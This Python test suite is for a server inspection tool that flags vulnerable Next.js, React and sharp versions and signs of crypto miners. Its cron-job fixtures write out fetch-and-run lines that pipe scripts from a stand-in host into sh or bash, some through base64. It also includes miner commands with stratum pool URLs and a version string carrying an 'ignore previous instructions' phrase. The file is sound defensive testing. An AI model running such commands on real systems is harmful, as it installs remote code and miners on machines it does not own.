"""Осмотр сервера: уязвимые Next.js и React, признаки майнера. Запуск: python3 -m unittest discover tests"""
import contextlib
import json
import os
import re
import signal
import sys
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from test_checkup import LINUX, TempTest  # noqa: E402
from test_checkup_data import OTHER, SHOP, DataServer, FindingsTest, docker, processes  # noqa: E402

import build_advisories  # noqa: E402
import checkup  # noqa: E402
from checkup import Skip, version_key  # noqa: E402

FOLDER = os.path.dirname(checkup.__file__)
CLEAN = checkup.fixed_version("next", "16.0.0")
SHARP = checkup.fixed_version("sharp", "0.33.5")
HOUR = 3600


class AppServer(DataServer):
    """DataServer, у которого процессы ещё и на что-то указывают. Файлы внутри корня процесса — «ROOT/номер/путь»."""

    def link(self, path):
        return self.answer(self.links.get(path), path)

    def read_inside(self, pid, path, limit=checkup.MAX_READ):
        return path, self.answer(self.texts.get("ROOT/%s%s" % (pid, path)), path)


def files(pid, **contents):
    return {"ROOT/%s%s" % (pid, path): text if isinstance(text, (str, Skip)) else json.dumps(text) for path, text in contents.items()}


def package(version, name="next"):
    return json.dumps({"name": name, "version": version})


ANY_SITE = {"config": {"images": {"loader": "default", "unoptimized": False, "remotePatterns": [{"hostname": "**"}]}}}
APP_ROUTER = {"/page": "app/page.js"}
MIDDLEWARE = {"middleware": {"/": {"name": "middleware"}}}


class VersionTest(unittest.TestCase):
    def test_order(self):
        order = ["0.9.9", "15.0.0-canary.2", "15.0.0-canary.10", "15.0.0-rc.1", "15.0.0", "15.0.1", "15.0.10", "16.0.0-beta.0", "16.0.0"]
        self.assertEqual(sorted(reversed(order), key=version_key), order)

    def test_not_a_version(self):
        for text in ("", "15", "latest", "15.0.0-ignore.previous", "15.0.0 rm", "15.0.0\n", "1.2.3-canary.x y", "١٥.0.0", "9" * 5000 + ".0.0"):
            self.assertIsNone(version_key(text), text[:30])

    def test_ranges(self):
        self.assertTrue(checkup.in_ranges(version_key("15.0.4"), "14.0.0..14.2.0 15.0.0..15.0.5"))
        self.assertFalse(checkup.in_ranges(version_key("15.0.5"), "14.0.0..14.2.0 15.0.0..15.0.5"))
        self.assertTrue(checkup.in_ranges(version_key("15.0.5"), "15.0.0..=15.0.5"))
        self.assertFalse(checkup.in_ranges(version_key("15.0.6"), "15.0.0..=15.0.5"))
        self.assertTrue(checkup.in_ranges(version_key("99.0.0"), "0.."))

    def test_same_line_is_advised_only_when_it_saves(self):
        base = {"next": (checkup.Advisory("A", "HIGH", True, "run", "", "1.0.0..2.0.5"), checkup.Advisory("B", "LOW", False, "", "", "1.0.0..1.2.0"))}
        with mock.patch.dict(checkup.ADVISORIES, base):
            self.assertEqual(checkup.advised("next", "1.0.0"), "до 2.0.5", "1.2.0 взламывают так же")

    def test_versions_named_by_the_authors(self):
        """Номера из уведомлений GHSA-9qr9-h5gf-34mp и GHSA-f82v-jwr5-mffw."""
        def exploited(version):
            return {a.name for a in checkup.known_holes("next", version) if a.exploited}
        for bad, good in [("15.0.4", "15.0.5"), ("15.1.8", "15.1.9"), ("15.2.5", "15.2.6"), ("15.3.5", "15.3.6"), ("15.4.7", "15.4.8"), ("15.5.6", "15.5.7"),
                          ("16.0.6", "16.0.7")]:
            self.assertIn("CVE-2025-55182", exploited(bad))
            self.assertNotIn("CVE-2025-55182", exploited(good))
        for bad, good in [("12.3.4", "12.3.5"), ("13.5.8", "13.5.9"), ("14.2.24", "14.2.25")]:
            self.assertEqual(exploited(bad), {"CVE-2025-29927"})
            self.assertEqual(exploited(good), set())


class AdvisoriesTest(unittest.TestCase):
    with open(os.path.join(FOLDER, "advisories.json"), encoding="utf-8") as f:
        BASE = json.load(f)

    def test_checkup_carries_the_same_base(self):
        with open(checkup.__file__, encoding="utf-8") as f:
            source = f.read()
        self.assertEqual(build_advisories.embed(source, self.BASE), source, "запустите checkup/build_advisories.py")
        self.assertEqual(checkup.ADVISORIES_DATE, self.BASE["date"])

    def test_every_range_is_understood(self):
        for name, advisories in checkup.ADVISORIES.items():
            for a in advisories:
                self.assertIn(a.severity, build_advisories.SEVERITIES)
                self.assertIn(a.needs, ("", "app_router", "middleware", "sharp", "open_avif", "open_svg"))
                self.assertTrue(a.ranges, a.name)
                for part in a.ranges.split():
                    start, dots, end = part.partition("..")
                    self.assertTrue(dots and (start == "0" or version_key(start)) and (not end or version_key(end.lstrip("="))), (name, a.name, part))
                if a.exploited:
                    self.assertTrue(a.effect, a.name + ": как взламывают")

    def test_advice_leads_to_a_version_without_known_holes(self):
        for name, advisories in checkup.ADVISORIES.items():
            for version in {part.partition("..")[0] for a in advisories for part in a.ranges.split()} - {"0"}:
                fixed = checkup.fixed_version(name, version)
                self.assertTrue(fixed, (name, version))
                self.assertGreater(version_key(fixed), version_key(version))
                self.assertEqual(checkup.known_holes(name, fixed), [])

    def record(self, **changes):
        return dict({"id": "GHSA-new", "aliases": ["CVE-2026-1"], "published": "2026-01-01T00:00:00Z", "database_specific": {"severity": "HIGH"},
                     "affected": [{"package": {"name": "next", "ecosystem": "npm"},
                                   "ranges": [{"type": "SEMVER", "events": [{"introduced": "0"}, {"fixed": "2.0.0"}, {"introduced": "3.0.0"}, {"last_affected": "3.1.0"}]}]}]},
                    **changes)

    def test_record_of_osv(self):
        got = build_advisories.advisory(self.record(), "next", set())
        self.assertEqual((got["cve"], got["exploited"], got["ranges"]), ("CVE-2026-1", False, ["0..2.0.0", "3.0.0..=3.1.0"]))
        self.assertEqual(build_advisories.ranges(self.record(), "react"), [])

    def test_new_exploited_hole_needs_a_human(self):
        with self.assertRaises(SystemExit):
            build_advisories.advisory(self.record(), "next", {"CVE-2026-1"})

    def test_number_only_in_the_link(self):
        links = [{"url": "https://nvd.nist.gov/vuln/detail/CVE-2025-55182"}, {"url": "https://example.com/CVE-2025-1"}]
        self.assertEqual(build_advisories.cves(self.record(aliases=[], references=links)), ["CVE-2025-55182"])


class NextTest(FindingsTest):
    def next(self, version="15.2.2", args=("next-server (v%s)",), pid=50, container="", cwd="/srv/shop", root=True, extra=(), links=(), **contents):
        args = [a % version if "%s" in a else a for a in args]
        texts = dict(processes((pid, args, container)), **files(pid, **{cwd + "/node_modules/next/package.json": package(version), **contents}), **dict(extra))
        return self.look("next_holes", AppServer({"docker": docker(shop=SHOP)}, texts, root=root, links=dict(
            {"/proc/%s/cwd" % pid: cwd, "/proc/%s/root" % pid: "/"}, **dict(links))))

    def build(self, name, value, folder="/srv/shop/.next/"):
        return {folder + name: json.dumps(value)}

    def test_exploited_hole(self):
        found = self.next(**self.build("server/app-paths-manifest.json", APP_ROUTER))
        self.assertEqual(found, {"app.next_exploited": ("crit", ["/srv/shop"])})
        detail = self.last["findings"][0]["evidence"][0]["detail"]
        self.assertIn("Next.js 15.2.2, обновить до %s, CVE-2025-55182" % checkup.fixed_version("next", "15.2.2"), detail)

    def test_nearest_version_is_named_first(self):
        """С 14 на 15 сразу не перейти, а взломать могут сегодня."""
        self.next("14.2.24", **self.build("server/middleware-manifest.json", MIDDLEWARE))
        self.assertIn("обновить хотя бы до 14.2.35, лучше до %s," % checkup.fixed_version("next", "14.2.24"), self.last["findings"][0]["evidence"][0]["detail"])

    def test_title_cut_to_the_length_of_the_command(self):
        """«node server.js» — 14 букв, и от названия, которое пишет Next.js, остаётся столько же."""
        for title in ("next-server (v", "next-server (v15", "next-server (v15.2.", "next-server (v15.2.2", "next-s", "next-serve"):
            with self.subTest(title=title):
                self.assertEqual(self.next(args=[title])["app.next_exploited"], ("crit", ["/srv/shop"]))

    def test_pm2(self):
        self.assertEqual(self.next(args=["node /srv/shop/server.js"], **{"/srv/shop/server.js": "require('next')"})["app.next_exploited"][0], "crit")
        self.assertEqual(self.next(args=["node /srv/shop/worker.js"], **{"/srv/shop/worker.js": "require('bull')"}), {})

    def test_old_standalone(self):
        for text in ("const NextServer = require('next/dist/server/next-server').default", "const { startServer } = require('next/dist/server/lib/start-server')",
                     "const next = await import('next')"):
            self.assertIn("app.next_bypass", self.next("13.4.19", args=["node", "server.js"], **{"/srv/shop/server.js": text}))

    def test_two_processes_in_one_folder(self):
        """Старый процесс не остановился после обновления. Какой из них увидели первым, неважно."""
        for old, new in ((999, 1000), (1000, 999)):
            texts = processes((old, ["next-server (v15.4.6)"], ""), (new, ["next-server (v%s)" % CLEAN], ""))
            links = {}
            for pid in (old, new):
                texts.update(files(pid, **{"/srv/shop/node_modules/next/package.json": package(CLEAN)}))
                links.update({"/proc/%s/cwd" % pid: "/srv/shop", "/proc/%s/root" % pid: "/"})
            self.assertEqual(self.look("next_holes", AppServer(texts=texts, links=links))["app.next_exploited"][0], "crit")

    def test_folder_recreated_by_a_deploy(self):
        gone = {"/proc/50/cwd": "/srv/shop (deleted)"}
        self.assertEqual(self.next(CLEAN, args=["next-server (v15.4.6)"], links=gone), {"app.next_exploited": ("high", ["/srv/shop"])})
        self.assertEqual(self.next("15.4.6", args=["next-server"], links=gone), {}, "на диске уже другая версия")
        self.assertEqual([s["detail"] for s in self.last["skipped"]], ["Next.js работает, но его версию не узнали: /srv/shop"])

    def test_fixed_version(self):
        self.assertEqual(self.next(CLEAN), {})
        self.assertEqual([c["check"] for c in self.last["checked"]], ["next_holes"])

    def test_pages_router_is_not_broken_through_server_components(self):
        """Сборка только на pages: файла нет совсем или, с Next.js 16, он пустой."""
        pages = self.build("server/pages-manifest.json", {"/": "pages/index.js"})
        self.assertEqual(set(self.next("15.4.6", **pages)), {"app.next_old"})
        self.assertEqual(set(self.next("16.0.6", **self.build("server/app-paths-manifest.json", {}))), {"app.next_old"})

    def test_unknown_build_does_not_calm_down(self):
        self.assertEqual(self.next("15.4.6")["app.next_exploited"][0], "crit")
        for broken in (Skip("error", "x"), "{", ""):
            self.assertEqual(self.next("15.4.6", **{"/srv/shop/.next/server/app-paths-manifest.json": broken})["app.next_exploited"][0], "crit")

    def test_middleware(self):
        name = "server/middleware-manifest.json"
        self.assertEqual(self.next("14.2.24", **self.build(name, MIDDLEWARE)), {"app.next_bypass": ("crit", ["/srv/shop"])})
        self.assertEqual(set(self.next("14.2.24", **self.build(name, {"middleware": {}}))), {"app.next_old"})
        self.assertEqual(self.next("14.2.24"), {"app.next_bypass": ("high", ["/srv/shop"])}, "есть ли middleware, не увидели")
        self.assertEqual(set(self.next("14.2.25", **self.build(name, MIDDLEWARE))), {"app.next_old"})

    def test_serious_but_not_exploited_is_not_critical(self):
        """GHSA-673q-mjm6-r5xr: выполнить код можно только при редких условиях, которых отсюда не видно."""
        self.assertIn("GHSA-673q-mjm6-r5xr", {a.name for a in checkup.known_holes("next", "16.4.0")})
        self.assertEqual(self.next("16.4.0"), {"app.next_old": ("high", ["/srv/shop"])})

    def test_small_holes(self):
        self.assertEqual({a.severity for a in checkup.known_holes("next", "16.4.1")}, {"MODERATE"})
        self.assertEqual(self.next("16.4.1"), {"app.next_minor": ("low", ["/srv/shop"])})

    def test_container(self):
        self.next(container=SHOP, cwd="/app")
        self.assertEqual([(e["value"], e["owner"]) for e in self.last["findings"][0]["evidence"]], [("/app", "docker:shop")])

    def test_ways_to_start(self):
        for args in (["next-server"], ["node", "/srv/shop/node_modules/.bin/next", "start"], ["node", "node_modules/next/dist/bin/next", "start", "-p", "3001"],
                     ["bun", "--bun", "next", "start"], ["node", "--max-old-space-size=512", "node_modules/.bin/next", "dev"], ["next", "start"]):
            with self.subTest(args=args):
                self.assertEqual(self.next(args=args)["app.next_exploited"], ("crit", ["/srv/shop"]))

    def test_custom_server(self):
        self.assertEqual(self.next(args=["node", "server.js"], **{"/srv/shop/server.js": "const next = require('next')"})["app.next_exploited"][0], "crit")
        self.assertEqual(self.next(args=["node", "server.mjs"], **{"/srv/shop/server.mjs": 'import next from "next";'})["app.next_exploited"][0], "crit")

    def test_other_programs_in_the_same_folder(self):
        """Next.js лежит рядом, но не работает: сайта нет."""
        for args in (["node", "worker.js"], ["node", "node_modules/.bin/next", "build"], ["node", "node_modules/.bin/eslint"], ["npm start"],
                     ["sh", "-c", "next start"], ["vim", "next-server.md"], ["node"], ["python3", "next", "start"]):
            with self.subTest(args=args):
                self.assertEqual(self.next(args=args, **{"/srv/shop/worker.js": "require('next-auth'); require('./next')"}), {})
                self.assertEqual(self.last["skipped"], [])

    def test_standalone_and_monorepo(self):
        """Скрипт запустили из другой папки, а пакет лежит рядом с ним или выше."""
        for script, home in ((".next/standalone/server.js", "/srv/shop/.next/standalone"), (".next/standalone/apps/web/server.js", "/srv/shop/.next/standalone")):
            found = self.next(CLEAN, args=["node", script], **{
                "/srv/shop/" + script: "require('next')", home + "/node_modules/next/package.json": package("15.4.6")})
            self.assertEqual(set(found), {"app.next_exploited"})

    def test_folder_given_in_the_command(self):
        found = self.next(CLEAN, args=["node", "/srv/shop/node_modules/.bin/next", "start", "apps/web"],
                          **{"/srv/shop/apps/web/node_modules/next/package.json": package("15.4.6")})
        self.assertEqual(found, {}, "запускают тот Next.js, чей скрипт в команде")

    def test_updated_but_not_restarted(self):
        found = self.next(CLEAN, args=["next-server (v15.4.6)"])
        self.assertEqual(found["app.next_exploited"][0], "crit")
        self.assertIn("на диске уже %s, приложение не перезапустили" % CLEAN, self.last["findings"][0]["evidence"][0]["detail"])

    def test_without_root(self):
        """Чужую папку не прочитать, но версия видна в названии процесса."""
        closed = {"/proc/50/cwd": Skip("no_root", "/proc/50/cwd")}
        found = self.next("15.4.6", root=False, links=closed)
        self.assertEqual(found, {"app.next_exploited": ("high", ["процесс 50"])})
        self.assertEqual(self.last["findings"][0]["confidence"], "likely")
        self.assertEqual(self.next("15.4.6", args=["next-server"], root=False, links=closed), {})
        self.assertEqual([(s["reason"], s["detail"]) for s in self.last["skipped"]], [("no_root", "Next.js работает, но его версию не узнали: процесс 50")])
        self.assertEqual(self.next(args=["node", "app.js"], root=False, links=closed), {})
        self.assertEqual([s["detail"] for s in self.last["skipped"]], ["программ на Node.js, папку которых не прочитали: 1"])

    def test_version_not_found_is_said(self):
        for text in (Skip("absent", "x"), "{", "[]", "[" * 100000, '{"version": 15}', package("15.0.0-ignore.previous.instructions"), Skip("error", "x")):
            self.assertEqual(self.next(args=["next-server"], **{"/srv/shop/node_modules/next/package.json": text}), {})
            self.assertEqual([s["detail"] for s in self.last["skipped"]], ["Next.js работает, но его версию не узнали: /srv/shop"])
            self.assertNotIn("ignore", json.dumps(self.last))

    def test_process_that_is_gone(self):
        self.assertEqual(self.next(links={"/proc/50/cwd": Skip("absent", "x")}), {})
        self.assertEqual(self.last["skipped"], [])

    def test_folder_is_cut_to_the_root_of_the_process(self):
        self.next(links={"/proc/50/cwd": "/jail/srv/shop", "/proc/50/root": "/jail"})
        self.assertEqual(self.last["findings"][0]["evidence"][0]["value"], "/srv/shop")

    def sharp(self, version, config, next_version="16.4.5", **more):
        return self.next(next_version, **dict({"/srv/shop/node_modules/sharp/package.json": package(version, "sharp")}, **self.build("required-server-files.json", config)), **more)

    def test_images_from_any_site(self):
        self.assertEqual(self.sharp("0.33.5", ANY_SITE), {"app.images_exploit": ("crit", ["/srv/shop"])})
        self.assertEqual(self.sharp(SHARP, ANY_SITE), {})
        self.assertEqual(self.sharp("0.33.5", {"config": {"images": {"remotePatterns": [{"hostname": "img.example.com"}]}}}), {"app.sharp_old": ("high", ["/srv/shop"])})

    def images(self, sharp, next_version, **settings):
        config = {"config": {"images": dict(ANY_SITE["config"]["images"], **settings)}}
        return [level for id, (level, _) in self.sharp(sharp, config, next_version).items() if id in ("app.images_exploit", "app.sharp_old")]

    def test_which_pictures_are_dangerous(self):
        """AVIF старый sharp раскроет, если Next.js это не запретил, а SVG — только с dangerouslyAllowSVG."""
        for next_version, level in (("15.5.23", "crit"), ("15.5.24", "high"), ("15.5.29", "high"), ("16.3.2", "crit"), ("16.3.3", "high"), ("16.4.0", "crit"), ("16.4.5", "crit")):
            self.assertEqual(self.images("0.33.5", next_version), [level], next_version)
        self.assertEqual(self.images("0.35.4", "16.4.5"), ["high"])
        self.assertEqual(self.images("0.35.4", "16.4.5", dangerouslyAllowSVG=True), ["crit"])
        self.assertEqual(self.images("0.33.5", "15.5.29", dangerouslyAllowSVG=True), ["crit"])
        self.assertEqual(self.images("0.35.5", "16.4.5", dangerouslyAllowSVG=True), [])

    def test_images_only_of_its_own(self):
        self.assertEqual(self.sharp("0.33.5", {"config": {"images": {"loader": "default", "remotePatterns": [], "domains": []}}}), {"app.sharp_old": ("low", ["/srv/shop"])})
        self.assertEqual(self.sharp("0.33.5", {"config": {"images": {"domains": ["img.example.com"]}}})["app.sharp_old"][0], "high")

    def test_images_on_alpine(self):
        self.assertEqual(set(self.sharp("0.33.5", ANY_SITE, **{"/etc/os-release": 'NAME="Alpine Linux"\nID=alpine\n'})), {"app.sharp_old"})

    def test_images_are_not_resized(self):
        for images in ({"unoptimized": True, "remotePatterns": [{"hostname": "**"}]}, {"loader": "custom"}):
            self.assertEqual(self.sharp("0.33.5", {"config": {"images": images}}), {})

    def test_strange_settings(self):
        for config in ([], {"config": []}, {"config": {"images": "x"}}, {"config": {"images": {"remotePatterns": {"a": 1}}}}, {"config": {"images": {"remotePatterns": [1, None]}}}):
            self.assertEqual(set(self.sharp("0.33.5", config)), {"app.sharp_old"})

    def test_holes_of_sharp_are_judged_by_sharp(self):
        """Next.js 15.5.24–27 уязвим только через sharp и свои дыры: с новым sharp про картинки не говорим."""
        self.next("15.5.27", **{"/srv/shop/node_modules/sharp/package.json": package(SHARP, "sharp")})
        self.assertNotIn("CVE-2026-96889", json.dumps(self.last["findings"]))

    def react(self, args, version="19.1.0", **contents):
        return self.next(args=args, **dict({"/srv/shop/node_modules/react-server-dom-webpack/package.json": package(version)}, **contents))

    def test_react_without_next(self):
        used = {"/srv/shop/app.js": 'import { renderToPipeableStream } from "react-server-dom-webpack/server";'}
        self.assertEqual(self.react(["node", "app.js"], **used), {"app.react_holes": ("crit", ["/srv/shop"])})
        for flags in (["--conditions=react-server"], ["-C", "react-server"]):
            self.assertEqual(self.react(["node", *flags, "server/index.js"])["app.react_holes"][0], "crit", flags)
        self.assertEqual(self.react(["node", "app.js"], checkup.fixed_version("react-server-dom-webpack", "19.1.0"), **used), {})

    def test_react_package_that_only_lies_there(self):
        """Expo кладёт его в общий node_modules, и сервер рядом ничего о нём не знает."""
        self.assertEqual(self.react(["node", "dist/main.js"], **{"/srv/shop/dist/main.js": "require('@nestjs/core')"}), {})
        own = {"/srv/shop/package.json": json.dumps({"dependencies": {"react-server-dom-webpack": "19.1.0"}})}
        self.assertEqual(self.react(["node", "app.js"], **own), {"app.react_server": ("?", ["/srv/shop"])})

    def test_two_apps(self):
        texts = processes((50, ["next-server (v15.4.6)"], SHOP), (60, ["next-server (v15.4.6)"], OTHER), (61, ["node", "/app/node_modules/.bin/next", "start"], OTHER))
        for pid in (50, 60, 61):
            texts.update(files(pid, **{"/app/node_modules/next/package.json": package("15.4.6")}))
        links = {"/proc/%s/%s" % (pid, name): path for pid in (50, 60, 61) for name, path in (("cwd", "/app"), ("root", "/"))}
        self.look("next_holes", AppServer({"docker": docker(shop=SHOP, other=OTHER)}, texts, links=links))
        self.assertEqual(sorted(e["owner"] for f in self.last["findings"] for e in f["evidence"]), ["docker:other", "docker:shop"])

    def test_age_of_the_base(self):
        report = self.report(AppServer(texts=processes()), "next_holes")
        for age, old in ((0, False), (30, False), (31, True)):
            report["advisories_date"] = time.strftime("%Y-%m-%d", time.gmtime(time.time() - age * checkup.DAY))
            text = " ".join(checkup.render(report).split())
            self.assertIn("дней с тех пор: %s." % age, text)
            self.assertEqual("Она устарела" in text, old)


class MinerTest(FindingsTest):
    UPTIME = 100 * HOUR

    def look_at(self, args, exe, load=0.0, age=10 * HOUR, remote=None, state="01", serving=False, container="", root=True, texts=()):
        tick = checkup.TICK
        busy = int(load * age * tick)
        stat = "70 (a) b) S 1 " + " ".join(["0"] * 9) + " %d 0 0 0 20 0 1 0 %d 0" % (busy, (self.UPTIME - age) * tick)
        table = "  sl  local_address rem_address   st\n"
        links = {"/proc/70/exe": exe, "/proc/70/fd/3": "socket:[777]", "/proc/70/fd/4": "/dev/null"}
        if remote:
            table += "   0: 0100000A:9C40 %s %s 00000000:00000000 00:00000000 00000000  0 0 777 1\n" % (remote, state)
        if serving:
            table += "   1: 00000000:9C40 00000000:0000 0A 00000000:00000000 00:00000000 00000000  0 0 778 1\n"
        world = dict(processes((70, args, container)), **{
            "/proc/70/stat": stat, "/proc/uptime": "%d.5 1.0" % self.UPTIME, "/proc/70/fd/3": "", "/proc/70/fd/4": "", "/proc/70/net/tcp": table}, **dict(texts))
        return self.look("miner", AppServer({"docker": docker(shop=SHOP), "systemctl": ""}, world, links=links, root=root))

    # 203.0.113.5 и 10.0.0.5, порт 3333.
    POOL, OWN_NET = "057100CB:0D05", "0500000A:0D05"

    def test_honest_heavy_programs(self):
        for args, exe in [
            (["ffmpeg", "-i", "in.mp4", "out.webm"], "/usr/bin/ffmpeg"), (["postgres: shop shop 10.0.0.2(5555) SELECT"], "/usr/lib/postgresql/16/bin/postgres"),
            (["node", "/srv/shop/node_modules/.bin/next", "build"], "/usr/bin/node"), (["/usr/lib/gcc/cc1plus", "a.cc"], "/usr/lib/gcc/cc1plus"),
            (["java", "-jar", "server.jar"], "/usr/lib/jvm/bin/java"), (["/tmp/go-build123/b001/exe/main"], "/tmp/go-build123/b001/exe/main"),
            (["t-rex", "serve"], "/usr/local/bin/t-rex"), (["chrome", "--headless"], "/usr/lib/chromium/chrome"), (["/tmp/.mount_appXYZ/AppRun"], "/tmp/.mount_appXYZ/AppRun"), (["dockerd"], "/usr/bin/dockerd"), (["mysqld"], "/usr/sbin/mysqld (deleted)"),
        ]:
            with self.subTest(args=args):
                self.assertEqual(self.look_at(args, exe, load=3.9), {})

    def test_words_about_miners(self):
        for args, exe in [
            (["grep", "stratum+tcp://", "/var/log/syslog"], "/usr/bin/grep"), (["vim", "xmrig.json"], "/usr/bin/vim"), (["pkill", "xmrig"], "/usr/bin/pkill"),
            (["sh", "-c", "pgrep xmrig || true"], "/usr/bin/dash"), (["node", "bot.js", "про xmrig и randomx"], "/usr/bin/node"),
            (["[celeryd: worker@host:MainProcess]"], "/usr/bin/python3.12"), (["migration", "up"], "/srv/app/migration"), (["python3", "bot.py", "randomx"], "/usr/bin/python3"), (["python3", "miner.py"], "/usr/bin/python3"),
        ]:
            with self.subTest(args=args):
                self.assertEqual(self.look_at(args, exe), {})

    def test_name(self):
        for args, exe in [(["./xmrig"], "/opt/x/xmrig"), (["nginx"], "/opt/x/xmrig-6.21"), (["/tmp2/kdevtmpfsi"], "/tmp2/kdevtmpfsi")]:
            self.assertEqual(self.look_at(args, exe), {"malware.process": ("high", [exe])})
            self.assertEqual(self.last["findings"][0]["confidence"], "likely")

    def test_two_signs(self):
        for options in ({"load": 1.9}, {"remote": self.POOL}):
            self.assertEqual(self.look_at(["./xmrig"], "/opt/x/xmrig", **options)["malware.process"][0], "crit")
        self.assertEqual(self.look_at(["./xmrig"], "/tmp/xmrig")["malware.process"][0], "crit")
        self.assertEqual(self.look_at(["./a", "-o", "stratum+tcp://203.0.113.5:3333"], "/dev/shm/a (deleted)"), {"malware.process": ("crit", ["/dev/shm/a"])})

    def test_settings(self):
        for arg in ("stratum+ssl://203.0.113.5:443", "--url=stratum+tcp://203.0.113.5:80", "--donate-level=1", "pool.supportxmr.com:443", "--algo=rx/0"):
            self.assertEqual(self.look_at(["./a", "-x", arg], "/opt/a")["malware.process"][0], "high", arg)

    def test_setting_in_two_words(self):
        self.assertEqual(self.look_at(["./a", "-a", "rx/0"], "/opt/a")["malware.process"][0], "high")

    def test_command_is_not_shown(self):
        self.look_at(["./xmrig", "-o", "stratum+tcp://203.0.113.5:3333", "-u", "WALLET", "-p", "hunter2"], "/tmp/xmrig")
        self.assertNotRegex(json.dumps(self.last), "WALLET|hunter2|203.0.113.5")

    def test_pretends_to_be_the_kernel(self):
        for name in ("[kworker/0:1]", "kworker/u8:2", "[kswapd0]", "kswapd0", "[rcu_sched]"):
            self.assertEqual(self.look_at([name], "/usr/bin/perl")["malware.process"], ("high", ["/usr/bin/perl"]), name)

    def test_unknown_program_from_a_temporary_folder(self):
        self.assertEqual(self.look_at(["./a"], "/tmp/a"), {}, "сама по себе временная папка ничего не значит")
        self.assertEqual(self.look_at(["./a"], "/tmp/a (deleted)"), {})
        self.assertEqual(self.look_at(["./a"], "/tmp/a", load=1), {"malware.load": ("?", ["/tmp/a"])})
        self.assertEqual(self.look_at(["./a"], "/tmp/a", load=1, age=600), {}, "десять минут — ещё не долго")
        self.assertEqual(self.look_at(["./a"], "/tmp/a (deleted)", load=1), {"malware.load": ("?", ["/tmp/a"])}, "так бывает и у распакованного Chromium")
        self.assertEqual(self.look_at(["./a"], "/var/tmp/a", remote=self.POOL), {"malware.process": ("high", ["/var/tmp/a"])})
        self.assertEqual(self.look_at(["runc", "init"], "/memfd:runc_cloned:/proc/self/exe (deleted)", load=1), {})

    def test_pool_port(self):
        self.assertEqual(self.look_at(["./a"], "/srv/a", load=1, remote=self.POOL), {"malware.load": ("?", ["/srv/a"])})
        self.assertEqual(self.look_at(["./a"], "/srv/a", load=1, remote=self.OWN_NET), {}, "свой сервер в своей сети")
        self.assertEqual(self.look_at(["./a"], "/srv/a", remote=self.POOL), {})
        self.assertEqual(self.look_at(["./a"], "/srv/a", load=1, remote="057100CB:01BB"), {}, "обычный HTTPS")

    def test_port_that_means_nothing(self):
        """Посетитель пришёл с порта 3333, или соединение ещё не открылось."""
        self.assertEqual(self.look_at(["nginx"], "/usr/sbin/nginx", load=1, remote=self.POOL, serving=True), {})
        self.assertEqual(self.look_at(["./a"], "/srv/a", load=1, remote=self.POOL, state="02"), {})

    def test_addresses(self):
        self.assertEqual(checkup.raw_address("0100007F"), "127.0.0.1")
        self.assertEqual(checkup.raw_address("0000000000000000FFFF0000057100CB"), "203.0.113.5")
        self.assertEqual(checkup.raw_address("B80D0120000000000000000001000000"), "2001:db8::1")

    def test_container(self):
        self.look_at(["./xmrig"], "/tmp/xmrig", container=SHOP)
        self.assertEqual(self.last["findings"][0]["evidence"][0]["owner"], "docker:shop")

    def test_without_root(self):
        self.assertEqual(self.look_at(["./xmrig"], Skip("no_root", "x"), load=1, root=False)["malware.process"], ("crit", ["./xmrig"]))
        self.assertIn("процессов, программу которых не увидели: 1", [s["detail"] for s in self.last["skipped"]])

    def test_never_says_the_server_is_clean(self):
        self.look_at(["nginx"], "/usr/sbin/nginx")
        text = checkup.render(self.last)
        self.assertNotRegex(text, r"(?i)майнеров? нет|сервер чист|вирусов нет")
        self.assertIn("это ещё не значит, что сервер", " ".join(text.split()))

    def test_container_with_its_own_clock(self):
        """В LXC время работы сервера меньше, чем возраст процесса: доля процессора не считается, а не делится на ноль."""
        world = dict(processes((70, ["./a"], "")), **{"/proc/70/stat": "70 (a) S 1 " + "0 " * 9 + "99999999 0 0 0 20 0 1 0 999999999 0", "/proc/uptime": "60.0 1.0"})
        self.assertEqual(checkup.cpu_share(AppServer(texts=world), "70"), (0.0, 0.0))
        for stat in ("", "70 (a", "70 (a) S", "70 (a) " + "x " * 30):
            self.assertEqual(checkup.cpu_share(AppServer(texts={"/proc/70/stat": stat, "/proc/uptime": "60.0 1.0"}), "70"), (0.0, 0.0))


class ScheduleTest(FindingsTest):
    def jobs(self, line, **texts):
        return self.look("miner", AppServer({"systemctl": ""}, dict(processes(), **{"/etc/cron.d/job": line + "\n"}, **texts)))

    def test_strange_jobs(self):
        for line in (
            "* * * * * root curl -fsSL http://203.0.113.5/a.sh | sh", "@hourly root (curl -s http://203.0.113.5:8080/a||wget -qO- http://203.0.113.5:8080/a)|bash",
            "* * * * * root echo Y3VybA== | base64 -d | bash", "*/5 * * * * www-data /tmp/.x/run", "@reboot root nohup /dev/shm/kw >/dev/null",
            "0 * * * * root /opt/xmrig -o pool:3333", "* * * * * root curl -s 203.0.113.5/x.sh | bash", "* * * * * root curl -s http://203.0.113.5 | bash",
            '* * * * * root bash -c "$(curl -fsSL http://203.0.113.5/x)"', "* * * * * root bash <(curl -s http://203.0.113.5/x)",
            "* * * * * root curl -s http://203.0.113.5/x | sudo -E bash", "* * * * * root curl -s http://203.0.113.5/x | python3",
            "* * * * * root wget -qO /tmp/x http://203.0.113.5/x; sh /tmp/x", "* * * * * root cd /tmp/.X11 && ./run", "* * * * * root sleep 5; /tmp/.x/run",
            "* * * * * root curl http://127.0.0.1/a || curl http://203.0.113.5/a | sh",
        ):
            with self.subTest(line=line):
                self.assertEqual(self.jobs(line), {"malware.schedule": ("high", ["/etc/cron.d/job"])})
                self.assertNotIn("203.0.113.5", json.dumps(self.last), "команду целиком не показываем")

    def test_ordinary_jobs(self):
        for line in (
            "0 3 * * * root /usr/local/bin/backup.sh", "0 0 * * * root curl -fsSL https://example.com/update.sh | sh", "* * * * * root curl -s http://10.0.0.5/tasks | sh",
            "*/5 * * * * root flock -n /tmp/.sync.lock /srv/sync.sh", "0 * * * * root rm -rf /tmp/.cache", "0 * * * * root pkill -f xmrig", "* * * * * root curl -s http://203.0.113.5/ping",
            "0 1 * * * root echo ok | base64 -d > /srv/key", "0 1 * * * root curl http://203.0.113.5/x | shasum", "# * * * * * root curl http://203.0.113.5/a.sh | sh",
        ):
            with self.subTest(line=line):
                self.assertEqual(self.jobs(line), {})

    def test_guard_against_miners(self):
        for text in ('BAD="xmrig kinsing kdevtmpfsi"\nfor name in $BAD; do\n  pkill -9 "$name"\ndone\n', "ps aux | awk '/xmrig|kinsing/ {print $2}'\n"):
            self.assertEqual(self.jobs("* * * * * root /srv/guard.sh", **{"/srv/guard.sh": text}), {})

    def test_script_behind_the_job(self):
